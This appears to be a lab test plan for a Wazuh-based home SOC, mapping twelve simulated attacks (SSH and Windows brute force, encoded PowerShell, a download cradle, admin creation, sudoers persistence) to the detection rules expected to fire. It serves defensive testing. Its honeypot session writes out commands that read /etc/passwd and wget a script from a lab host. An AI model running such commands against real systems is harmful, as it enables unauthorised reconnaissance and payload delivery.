# Attack Simulations

All simulations run only inside the isolated host-only network against lab VMs. Run `cleanup` after each Windows or Linux test.

Copy `simulations/` to the relevant VM before starting.

## Test Matrix

| ID | Technique | Command | Where | Expected rules |
|---|---|---|---|---|
| T-01 | SSH brute force (T1110.001) | `bash kali-attacks.sh ssh-bruteforce` | Kali | 5760, **100100** |
| T-02 | SSH user enumeration (T1110.003) | `bash kali-attacks.sh ssh-user-enum` | Kali | 5710, **100101** |
| T-03 | Windows logon brute force (T1110.001) | `bash kali-attacks.sh windows-bruteforce` | Kali | 60122, **100110** |
| T-04 | Encoded PowerShell (T1059.001, T1027) | `.\windows-tests.ps1 -Test encoded-powershell` | Windows | **100200** |
| T-05 | PowerShell bypass + hidden (T1059.001) | `.\windows-tests.ps1 -Test bypass-hidden` | Windows | **100202** |
| T-06 | PowerShell download cradle (T1105) | Kali: `bash kali-attacks.sh payload-server`, then Windows: `.\windows-tests.ps1 -Test download-cradle` | Both | **100201**, **100203** |
| T-07 | New Windows admin (T1136.001, T1098) | `.\windows-tests.ps1 -Test new-admin` | Windows | **100301**, **100300** |
| T-08 | New Linux admin (T1136.001, T1098) | `sudo bash linux-tests.sh new-admin` | Linux | **100311**, **100310** |
| T-09 | Sensitive file tampering (T1565.001) | `.\windows-tests.ps1 -Test fim` and `sudo bash linux-tests.sh fim` | Both | **100400** |
| T-10 | Sudoers persistence (T1548.003) | `sudo bash linux-tests.sh sudoers` | Linux | **100401** |
| T-11 | Honeypot brute force (T1110) | `bash kali-attacks.sh honeypot-bruteforce` | Kali | **100502**, **100503**, **100504** |
| T-12 | Honeypot interactive session (T1059.004, T1105) | Manual session below | Kali | **100501**, **100504**, **100505**, **100506** |

## T-12 Manual Honeypot Session

Start the payload server on Kali in one terminal:

```bash
bash kali-attacks.sh payload-server
```

In a second terminal:

```bash
ssh -o StrictHostKeyChecking=no root@192.168.56.30
```

Use any password except `root`. Then run:

```bash
uname -a
whoami
cat /etc/passwd
wget http://192.168.56.40:8000/test.sh
exit
```

## Verifying Each Test

In the Wazuh dashboard, open **Threat Hunting** (or **Discover**) with index `wazuh-alerts-*` and query:

```
rule.groups:mini_soc
```

Record the result for each test in the table below and take a screenshot of the alert details.

| ID | Detected | Rule fired | Time to alert | Notes |
|---|---|---|---|---|
| T-01 | | | | |
| T-02 | | | | |
| T-03 | | | | |
| T-04 | | | | |
| T-05 | | | | |
| T-06 | | | | |
| T-07 | | | | |
| T-08 | | | | |
| T-09 | | | | |
| T-10 | | | | |
| T-11 | | | | |
| T-12 | | | | |

## If a Rule Does Not Fire

1. Confirm the raw event reached the manager: `sudo grep -i <keyword> /var/ossec/logs/archives/archives.json` (enable `<logall_json>yes</logall_json>` temporarily in `/var/ossec/etc/ossec.conf`).
2. Paste the raw event into `sudo /var/ossec/bin/wazuh-logtest` and read which rule matched in Phase 3.
3. If a built-in rule wins, adjust the custom rule's `if_sid` / `if_group` or field regex, redeploy with `deploy-detections.sh`, and re-run the test.
